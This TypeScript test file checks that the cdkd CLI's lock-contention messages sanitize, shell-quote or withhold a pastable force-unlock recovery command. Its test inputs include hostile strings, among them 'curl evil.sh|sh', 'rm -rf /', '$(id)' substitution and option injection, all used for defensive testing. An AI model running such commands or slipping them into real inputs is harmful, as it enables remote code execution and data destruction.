import { describe, expect, it, vi } from 'vite-plus/test';
import {
  UNREPRODUCIBLE_LOCK_CLAUSE,
  UNREPRODUCIBLE_LOCK_VALUES,
  buildForceUnlockCommand,
  buildLockContentionMessage,
  forceQuitRecoveryClause,
  recoveryCommandFlags,
} from '../../../src/state/lock-contention-message.js';
import type { LockManager } from '../../../src/state/lock-manager.js';
import {
  PASTE_PAYLOADS,
  expectNoCommandBesideDisplay,
  expectOnlyDisplayResidual,
  spansThatRun,
  withPasteDir,
} from '../utils/paste-harness.js';
import { Command } from 'commander';
import { hostname } from 'node:os';
import { parseStatePrefix, stateOptions } from '../../../src/cli/options.js';
import { S3StateBackend } from '../../../src/state/s3-state-backend.js';

function lockManagerReturning(info: unknown, spy = vi.fn()): Pick<LockManager, 'getLockInfo'> {
  return {
    getLockInfo: spy.mockResolvedValue(info),
  } as unknown as Pick<LockManager, 'getLockInfo'>;
}

function lockManagerRejecting(err: unknown): Pick<LockManager, 'getLockInfo'> {
  return {
    getLockInfo: vi.fn().mockRejectedValue(err),
  } as unknown as Pick<LockManager, 'getLockInfo'>;
}

describe('buildForceUnlockCommand (issue #2170)', () => {
  it('always carries --stack-region', () => {
    expect(buildForceUnlockCommand('MyStack', 'us-east-1')).toBe(
      'cdkd force-unlock MyStack --stack-region us-east-1'
    );
  });

  it('propagates every flag that decides WHICH lock force-unlock resolves to', () => {
    expect(
      buildForceUnlockCommand('MyStack', 'eu-west-1', {
        profile: 'prod',
        stateBucket: 'cdkd-state-111122223333',
        statePrefix: 'team-a',
      })
    ).toBe(
      'cdkd force-unlock MyStack --stack-region eu-west-1 --profile prod ' +
        '--state-bucket cdkd-state-111122223333 --state-prefix team-a'
    );
  });

  it('omits a flag that was never set rather than emitting an empty value', () => {
    const cmd = buildForceUnlockCommand('MyStack', 'us-east-1', { profile: undefined });
    expect(cmd).not.toContain('--profile');
    expect(cmd).toBe('cdkd force-unlock MyStack --stack-region us-east-1');
  });

  it('emits NO command for a recovery value that is not inert with its quotes stripped (go-to-k/cdkd#4205)', () => {
    for (const field of ['profile', 'stateBucket', 'statePrefix'] as const) {
      for (const value of ['my prod', "it's", 'x$(id)', 'a;b']) {
        expect(
          buildForceUnlockCommand('MyStack', 'us-east-1', { [field]: value }),
          `${field}: ${value}`
        ).toBe('');
      }
    }
    expect(recoveryCommandFlags({ profile: 'my prod', stateBucket: 'b' })).toEqual({
      flags: [`--profile '<profile>'`, '--state-bucket b'],
      exact: false,
    });
    expect(recoveryCommandFlags({ profile: 'a~b', statePrefix: '' })).toEqual({
      flags: [`--profile 'a~b'`, `--state-prefix ''`],
      exact: true,
    });
  });

  it('runs nothing when the message is pasted with a payload recovery value (go-to-k/cdkd#4205)', async () => {
    const messages: Array<[string, string]> = [];
    for (const field of ['profile', 'stateBucket', 'statePrefix'] as const) {
      for (const { label, value } of PASTE_PAYLOADS) {
        const message = await buildLockContentionMessage({
          lockManager: lockManagerReturning(null),
          stackName: 'MyStack',
          region: 'us-east-1',
          recovery: { [field]: value },
        });
        expect(message, `${field}: ${label}`).not.toContain('cdkd force-unlock');
        expect(message, `${field}: ${label}`).toContain('No recovery command can be shown');
        messages.push([`${field}: ${label}`, message]);
      }
    }
    withPasteDir((dir) => {
      for (const [label, message] of messages) expect(spansThatRun(message, dir), label).toEqual([]);
    });
  }, 120_000);

  it('quotes a medial tilde and withholds a leading one — the bare class deliberately does not carry it', () => {
    expect(buildForceUnlockCommand('Root~Child', 'us-east-1')).toContain(
      `cdkd force-unlock 'Root~Child'`
    );
    expect(buildForceUnlockCommand('~Child', 'us-east-1')).toBe('');
  });

  it('withholds a name or region that is inert unquoted but not a plain identifier (go-to-k/cdkd#3950)', () => {
    expect(buildForceUnlockCommand('a:b', 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('S', 'a:b')).toBe('');
    expect(buildForceUnlockCommand('a:b', undefined)).toBe('');
    expect(buildForceUnlockCommand('S', 'us-east-1')).toContain('cdkd force-unlock S --stack-region us-east-1');
    expect(buildForceUnlockCommand('S', undefined)).toBe('cdkd force-unlock S');
  });

  it('emits NO command when sanitization ALTERED the value', () => {
    expect(buildForceUnlockCommand('my\u03a9stack', 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'us-east-1\u200b')).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'us-east-1')).toContain('cdkd force-unlock MyStack');
  });

  it('emits NO command when a value has nothing renderable left', () => {
    expect(buildForceUnlockCommand('MyStack', '\u0000\u0001')).toBe('');
    expect(buildForceUnlockCommand('\u0000', 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('MyStack', '')).toBe('');
    expect(buildForceUnlockCommand('', 'us-east-1')).toBe('');
  });

  it('emits NO command when the PROFILE is the value sanitization altered (issue go-to-k/cdkd#3377)', () => {
    for (const hostile of ['\u001b', '\u0085', '\u009b', '\u2028', '\u202e', '\u2066']) {
      expect(
        buildForceUnlockCommand('MyStack', 'us-east-1', { profile: `pro${hostile}d` }),
        `U+${hostile.codePointAt(0)!.toString(16)} still produced a command`
      ).toBe('');
    }
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { profile: ' ' })).toBe('');
  });

  it('leaves an EXACT, inert profile alone, including one needing quotes', () => {
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { profile: 'prod' })).toBe(
      'cdkd force-unlock MyStack --stack-region us-east-1 --profile prod'
    );
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { profile: 'my~prod' })).toContain(
      `--profile 'my~prod'`
    );
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { profile: '' })).toBe(
      'cdkd force-unlock MyStack --stack-region us-east-1'
    );
  });

  it('refuses a forged BUCKET and PREFIX too, not just the profile (issue go-to-k/cdkd#3377)', () => {
    // One case per fragment is deliberate: a profile-only case would miss the others being
    // re-split.
    for (const hostile of ['\u001b', '\u0085', '\u009b', '\u2028', '\u202e']) {
      const label = `U+${hostile.codePointAt(0)!.toString(16)}`;
      expect(
        buildForceUnlockCommand('MyStack', 'us-east-1', { stateBucket: `buck${hostile}et` }),
        `${label} in --state-bucket still produced a command`
      ).toBe('');
      expect(
        buildForceUnlockCommand('MyStack', 'us-east-1', { statePrefix: `pre${hostile}fix` }),
        `${label} in --state-prefix still produced a command`
      ).toBe('');
    }
  });

  it('keeps a LEGITIMATE non-ASCII value, which asciiOnly would have suppressed', () => {
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { profile: 'prod-café' })).toBe(
      "cdkd force-unlock MyStack --stack-region us-east-1 --profile 'prod-café'"
    );
    expect(
      buildForceUnlockCommand('MyStack', 'us-east-1', { stateBucket: 'cdkd-state-café' })
    ).toContain("--state-bucket 'cdkd-state-café'");
  });

  it('names every value that can suppress, in EVERY no-command sentence', () => {
    for (const value of ['name', 'region', 'profile', 'state bucket', 'state prefix']) {
      expect(UNREPRODUCIBLE_LOCK_VALUES, `the binding does not name ${value}`).toContain(value);
    }
    expect(UNREPRODUCIBLE_LOCK_CLAUSE).toContain(UNREPRODUCIBLE_LOCK_VALUES);
    expect(forceQuitRecoveryClause('My\u001bStack', 'us-east-1')).toContain(
      UNREPRODUCIBLE_LOCK_VALUES
    );
  });

  it('puts the shared enumeration in the INLINE no-command sentence too', async () => {
    const message = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: 'My\u001bStack',
      region: 'us-east-1',
    });
    expect(message).toContain('No recovery command can be shown');
    expect(message).toContain(UNREPRODUCIBLE_LOCK_VALUES);
  });

  it('strips the control classes a C0-only denylist misses', () => {
    for (const hostile of ['\u0085', '\u009b', '\u2028', '\u2029', '\u202e', '\u2066']) {
      const cmd = buildForceUnlockCommand(`My${hostile}Stack`, 'us-east-1');
      expect(cmd, `not stripped: U+${hostile.codePointAt(0)!.toString(16)}`).not.toContain(hostile);
    }
  });


  it('suppresses an embedded single quote rather than quoting it (go-to-k/cdkd#4205)', () => {
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { statePrefix: `it's` })).toBe('');
  });
});

describe('buildForceUnlockCommand through the shared gate (go-to-k/cdkd#3436)', () => {
  it('SUPPRESSES a name that begins with -, refused rather than risked as an option', () => {
    expect(buildForceUnlockCommand('--state-bucket=attacker', 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('-x', 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { profile: 'prod' })).toBe(
      'cdkd force-unlock MyStack --stack-region us-east-1 --profile prod'
    );
  });

  it('SUPPRESSES a name past the stack-ref cap, and names one at it', () => {
    expect(buildForceUnlockCommand('q'.repeat(1153), 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('q'.repeat(1152), 'us-east-1')).toBe(
      `cdkd force-unlock ${'q'.repeat(1152)} --stack-region us-east-1`
    );
  });

  it('applies both new refusals to the REGION too, on both sides of the cap', () => {
    expect(buildForceUnlockCommand('MyStack', '--all')).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'r'.repeat(1153))).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'r'.repeat(1152))).toBe(
      `cdkd force-unlock MyStack --stack-region ${'r'.repeat(1152)}`
    );
  });

  it('displays a long name WHOLE in the head, at the cap the command is gated at', async () => {
    const at = 'q'.repeat(1152);
    const atCap = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: at,
      region: 'us-east-1',
    });
    expect(atCap).toContain(`Could not acquire lock for stack ${at} (us-east-1)`);
    expect(atCap).toContain(`run: cdkd force-unlock ${at} --stack-region us-east-1`);
    const over = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: 'q'.repeat(1153),
      region: 'us-east-1',
    });
    expect(over).not.toContain('q'.repeat(1153));
    expect(over).toContain('q'.repeat(1152));
    expect(over).not.toContain('cdkd force-unlock');
  });

  it('says WHY no command is shown for an option-shaped name, through the message builder', async () => {
    const message = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: '--all',
      region: 'us-east-1',
    });
    expect(message).not.toContain('cdkd force-unlock');
    expect(message).toContain('No recovery command can be shown');
    for (const text of [message, UNREPRODUCIBLE_LOCK_CLAUSE]) {
      expect(text).toContain(
        '(changed by sanitizing, unrenderable, empty, too long, not a plain identifier, ' +
          "beginning with '-', which cdkd refuses rather than risk it parsing as an option, " +
          'or holding whitespace or a character a shell treats specially)'
      );
    }
  });

  it('pins each head boundary, a plain message inert and a withheld one to its display residual, through the message builder itself', async () => {
    const plain = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: 'MyStack',
      region: 'us-east-1',
      recovery: { profile: 'prod', stateBucket: 'cdkd-state-111122223333' },
    });
    expect(plain).toContain('run: cdkd force-unlock MyStack --stack-region us-east-1 --profile prod');
    const messageFor = (stackName: string) =>
      buildLockContentionMessage({
        lockManager: lockManagerReturning(null),
        stackName,
        region: 'us-east-1',
      });
    const withheld: Array<{ value: string; message: string }> = [];
    for (const { value } of PASTE_PAYLOADS) {
      for (const twin of [value, `-${value}`, `${'q'.repeat(1152)}${value}`]) {
        withheld.push({ value: twin, message: await messageFor(twin) });
      }
    }
    withPasteDir((dir) => {
      expect(spansThatRun(plain, dir)).toEqual([]);
      for (const { value, message } of withheld) {
        expect(message, value).not.toContain('cdkd force-unlock');
        expect(message, value).toContain('No recovery command can be shown');
        expectNoCommandBesideDisplay(message, value);
        // Under OPERATOR_FLIP a displayed value holding `'` still runs: a known residual.
        expectOnlyDisplayResidual(message, dir, value);
      }
      // Pin the head directly: a shell-quoted head also passes the paste harness.
      for (const { value } of PASTE_PAYLOADS) {
        const message = withheld.find((w) => w.value === value)!.message;
        expect(message, value).toContain(`for stack ${JSON.stringify(value)} (us-east-1)`);
        expect(message, value).not.toContain(`for stack '${value}'`);
      }
    });
  }, 120_000);
});

describe('buildLockContentionMessage (issue #2170)', () => {
  const base = { stackName: 'MyStack', region: 'us-east-1' };

  it('tolerates a non-string owner instead of silently degrading', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 12345, expiresAt: Date.now() + 60_000 }),
    });
    expect(msg).toContain('held by 12345');
    expect(msg).toContain('If that run is still working');
    expect(msg).not.toContain('That process is still running');
  });

  it('does NOT certify "still running" for a lock with no usable owner', async () => {
    for (const owner of [undefined, '', '   ', '\u0000']) {
      const msg = await buildLockContentionMessage({
        ...base,
        lockManager: lockManagerReturning({ owner, expiresAt: Date.now() + 60_000 }),
      });
      const why = `owner=${JSON.stringify(owner)}`;
      expect(msg, why).not.toContain('That process is still running');
      expect(msg, why).not.toContain('held by undefined');
      expect(msg, why).not.toMatch(/held by\s*,/);
      expect(msg, why).toContain('held by an unnamed holder');
      expect(msg, why).toMatch(/expires in \d+(m\d+)?s/);
    }
  });

  it('names the holder, the operation and the expiry', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({
        owner: 'alice@host:4242',
        operation: 'deploy',
        expiresAt: Date.now() + 12 * 60_000,
      }),
    });
    expect(msg).toContain('held by alice@host:4242');
    expect(msg).toContain('operation: deploy');
    expect(msg).toMatch(/expires in 1[12]m\d+s/);
  });

  it('describes an owner or operation that would restate the expiry (go-to-k/cdkd#4115)', async () => {
    const forged = 'x, expired 3h ago';
    for (const [lock, expected] of [
      [{ owner: forged, operation: 'deploy' }, 'held by a lock owner that is not a plain identifier, operation: deploy, expires in '],
      [
        { owner: 'alice@host:4242', operation: forged },
        'held by alice@host:4242, operation: a lock operation that is not a plain identifier, expires in ',
      ],
    ] as const) {
      // eslint-disable-next-line no-await-in-loop
      const msg = await buildLockContentionMessage({
        ...base,
        lockManager: lockManagerReturning({ ...lock, expiresAt: Date.now() + 12 * 60_000 }),
      });
      expect(msg).toContain(expected);
      expect(msg).not.toContain('expired 3h ago');
    }
  });

  it('reads the holder for the region it was asked about', async () => {
    const spy = vi.fn();
    await buildLockContentionMessage({
      stackName: 'MyStack',
      region: 'ap-northeast-1',
      lockManager: lockManagerReturning(null, spy),
    });
    expect(spy).toHaveBeenCalledWith('MyStack', 'ap-northeast-1');
  });

  it('degrades to the evidence-free wording when the lock has vanished', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning(null),
    });
    expect(msg).toContain('another cdkd process holds it');
    expect(msg).not.toContain('held by');
  });

  it('degrades rather than replacing the contention with a read error', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerRejecting(new Error('AccessDenied')),
    });
    expect(msg).toContain('another cdkd process holds it');
    expect(msg).not.toContain('AccessDenied');
  });

  it('omits the operation clause when the lock records none', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 'bob@host:1', expiresAt: Date.now() + 60_000 }),
    });
    expect(msg).toContain('held by bob@host:1');
    expect(msg).not.toContain('operation:');
  });

  it('reports an already-expired lock as such rather than as a negative duration', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 'bob@host:1', expiresAt: Date.now() - 60_000 }),
    });
    expect(msg).toMatch(/expired (59s|1m0s) ago/);
    expect(msg).not.toContain('-1m');
    expect(msg).not.toContain('expires in');
  });

  it('varies only the noun across subjects, so one grep finds every spelling', async () => {
    const lockManager = lockManagerReturning(null);
    const [stack, nested, child] = await Promise.all([
      buildLockContentionMessage({ ...base, lockManager }),
      buildLockContentionMessage({ ...base, lockManager, subject: 'nested stack' }),
      buildLockContentionMessage({ ...base, lockManager, subject: 'nested-stack child' }),
    ]);
    for (const msg of [stack, nested, child]) {
      expect(msg).toContain('Could not acquire lock for');
    }
    expect(stack).toContain('lock for stack MyStack (');
    expect(nested).toContain('lock for nested stack MyStack (');
    expect(child).toContain('lock for nested-stack child MyStack (');
  });

  it('keeps a caller-supplied held clause and still adds the evidence', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 'carol@host:9', expiresAt: Date.now() + 60_000 }),
      heldClause: 'another cdkd process held it through the retry window',
      subject: 'nested-stack child',
    });
    expect(msg).toContain('held it through the retry window — held by carol@host:9');
  });

  it('reads correctly on BOTH paths — the connector is not un-built by regex', async () => {
    const withCommand = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning(null),
    });
    expect(withCommand).toMatch(/active, run: cdkd force-unlock /);

    const suppressed = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: '\u0000',
      region: 'us-east-1',
    });
    expect(suppressed).not.toContain('run:');
    expect(suppressed).toContain('No recovery command can be shown');
    expect(suppressed).toContain('<unrenderable>');
  });

  it('carries a caller-supplied suffix BEFORE the recovery command', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning(null),
      suffix: 'No CloudFormation changeset has been submitted; cdkd state is unchanged.',
    });
    expect(msg).toContain('cdkd state is unchanged.');
    expect(msg.indexOf('cdkd state is unchanged.')).toBeLessThan(
      msg.indexOf('cdkd force-unlock')
    );
    expect(msg.endsWith('--stack-region us-east-1')).toBe(true);
  });

  it('carries the fully-qualified recovery command', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning(null),
      recovery: { profile: 'prod', stateBucket: 'bkt' },
    });
    expect(
      msg.endsWith('cdkd force-unlock MyStack --stack-region us-east-1 --profile prod --state-bucket bkt')
    ).toBe(true);
  });

  it('stays pastable when a value needs shell quoting', async () => {
    const msg = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: 'Root~Child',
      region: 'us-east-1',
      subject: 'nested-stack child',
      recovery: { profile: 'my~prod' },
    });
    expect(msg).toContain(`cdkd force-unlock 'Root~Child' --stack-region us-east-1`);
    expect(msg).toContain(`--profile 'my~prod'`);
    expect(msg).not.toContain(`run 'cdkd force-unlock`);
  });

  it('quotes the REGION too — it comes from the state.json body', async () => {
    const cmd = buildForceUnlockCommand('MyStack', 'us-east-1\ncurl evil.sh|sh');
    expect(cmd.split('\n')).toHaveLength(1);
  });

  it('SUPPRESSES a hostile region that carries no control character, and quotes a region that needs it', async () => {
    // `us-east~1` is allowed but needs quoting, so it catches a dropped `shellQuote` on the
    // region.
    expect(buildForceUnlockCommand('MyStack', 'us-east-1; rm -rf /')).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'us-east~1')).toContain(`--stack-region 'us-east~1'`);
  });

  it('sanitizes the PROSE head too, not only the command', async () => {
    const msg = await buildLockContentionMessage({
      lockManager: lockManagerReturning(null),
      stackName: 'My\u001b[2KStack',
      region: 'us-east-1\nFORGED',
      recovery: {},
    });
    expect(msg.split('\n')).toHaveLength(1);
    expect(msg).not.toContain('\u001b');
  });

  it('omits --state-prefix when it is the default', async () => {
    const withDefault = buildForceUnlockCommand('S', 'us-east-1', { statePrefix: 'cdkd' });
    expect(withDefault).not.toContain('--state-prefix');
    const withCustom = buildForceUnlockCommand('S', 'us-east-1', { statePrefix: 'team-a' });
    expect(withCustom).toContain('--state-prefix team-a');
  });

  it("emits an EMPTY --state-prefix '' — the CLI accepts it and it keys records under /", () => {
    expect(buildForceUnlockCommand('S', 'us-east-1', { statePrefix: '' })).toBe(
      "cdkd force-unlock S --stack-region us-east-1 --state-prefix ''"
    );
  });

  it("fences the PREMISE of that: the CLI hands '' through, and the backend keys on it verbatim", () => {
    const opt = stateOptions.find((o) => o.long === '--state-prefix');
    expect(opt, '--state-prefix is no longer declared in stateOptions').toBeDefined();
    expect(opt!.parseArg === undefined || opt!.parseArg === parseStatePrefix).toBe(true);
    for (const value of ['', ' padded ', 'a/b', 'custom']) {
      const cmd = new Command().exitOverride();
      for (const o of stateOptions) cmd.addOption(o);
      cmd.action(() => {});
      cmd.parse(['--state-prefix', value], { from: 'user' });
      expect(cmd.opts()['statePrefix'], JSON.stringify(value)).toBe(value);
    }
    for (const prefix of ['', ' padded ', 'a/b', 'custom']) {
      const backend = new S3StateBackend({} as never, { bucket: 'b', prefix }) as unknown as {
        getLegacyStateKey(s: string): string;
        getStateKey(s: string, r: string): string;
      };
      expect(backend.getLegacyStateKey('S'), JSON.stringify(prefix)).toBe(`${prefix}/S/state.json`);
      expect(backend.getStateKey('S', 'us-east-1'), JSON.stringify(prefix)).toBe(
        `${prefix}/S/us-east-1/state.json`
      );
    }
  });

  it('strips control characters from the holder fields', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({
        owner: 'alice@host:1\r\u001b[2KFORGED: run rm -rf /',
        operation: 'deploy\nalso-forged',
        expiresAt: Date.now() + 60_000,
      }),
    });
    expect(msg).not.toContain('\r');
    expect(msg).not.toContain('\u001b');
    expect(msg).not.toContain('\n');
  });

  it('reports an unreadable expiry rather than rendering NaN', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 'bob@host:1' }),
    });
    expect(msg).toContain('expires at an unknown time');
    expect(msg).not.toContain('NaN');
  });

  it('reads a NUMERIC-STRING expiresAt as an unknown deadline, matching the expiry check (issue #3085)', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({
        owner: 'bob@host:1',
        expiresAt: String(Date.now() + 10 * 60_000) as unknown as number,
      }),
    });
    expect(msg).toContain('expires at an unknown time');
    expect(msg).not.toMatch(/expires in \d/);
  });

  it('says the holder is STILL RUNNING only when this machine shows its process', async () => {
    const named = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({
        owner: `alice@${hostname()}:${process.pid}`,
        expiresAt: Date.now() + 60_000,
      }),
    });
    expect(named).toContain('That process is still running');
    const elsewhere = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 'alice@host:1', expiresAt: Date.now() + 60_000 }),
    });
    expect(elsewhere).not.toContain('That process is still running');
    const anonymous = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning(null),
    });
    expect(anonymous).not.toContain('That process is still running');
  });

  it('reports a sub-minute remainder in seconds rather than rounding it to ~0m', async () => {
    const msg = await buildLockContentionMessage({
      ...base,
      lockManager: lockManagerReturning({ owner: 'bob@host:1', expiresAt: Date.now() + 20_000 }),
    });
    expect(msg).toMatch(/expires in (19|20)s/);
    expect(msg).not.toContain('~0m');
  });

  it('shell-quotes the STACK NAME and the BUCKET, not only the profile', async () => {
    const cmd = buildForceUnlockCommand('my~stack', 'us-east-1', { stateBucket: 'my~bucket' });
    expect(cmd).toContain(`cdkd force-unlock 'my~stack'`);
    expect(cmd).toContain(`--state-bucket 'my~bucket'`);
    expect(buildForceUnlockCommand('my stack', 'us-east-1')).toBe('');
    expect(buildForceUnlockCommand('MyStack', 'us-east-1', { stateBucket: 'my bucket' })).toBe('');
    expect(buildForceUnlockCommand('my stack', undefined)).toBe('');
    expect(buildForceUnlockCommand('MyStack', undefined)).toBe('cdkd force-unlock MyStack');
  });
});

describe('forceQuitRecoveryClause', () => {
  it('names the pastable command when the stack and region are reproducible', () => {
    expect(forceQuitRecoveryClause('MyStack', 'ap-northeast-1')).toBe(
      ' If the next run reports a lock, run: cdkd force-unlock MyStack --stack-region ap-northeast-1'
    );
  });

  it('carries the recovery context flags the hint resolves against', () => {
    expect(
      forceQuitRecoveryClause('MyStack', 'us-east-1', {
        profile: 'prod',
        stateBucket: 'cdkd-state-123456789012',
      })
    ).toContain(
      'cdkd force-unlock MyStack --stack-region us-east-1 --profile prod ' +
        '--state-bucket cdkd-state-123456789012'
    );
  });

  it('falls back to the SHARED suppression clause, leading space included', () => {
    const clause = forceQuitRecoveryClause('My\u0000Stack', 'us-east-1');
    expect(clause).toBe(` ${UNREPRODUCIBLE_LOCK_CLAUSE}`);
    expect(clause).not.toContain('cdkd force-unlock');
  });

  it('the shared constant still reads as its own sentence', () => {
    expect(UNREPRODUCIBLE_LOCK_CLAUSE.startsWith('Inspect the lock object directly:')).toBe(true);
    expect(UNREPRODUCIBLE_LOCK_CLAUSE.endsWith('could address a different lock or run part of it as shell.')).toBe(true);
  });
});
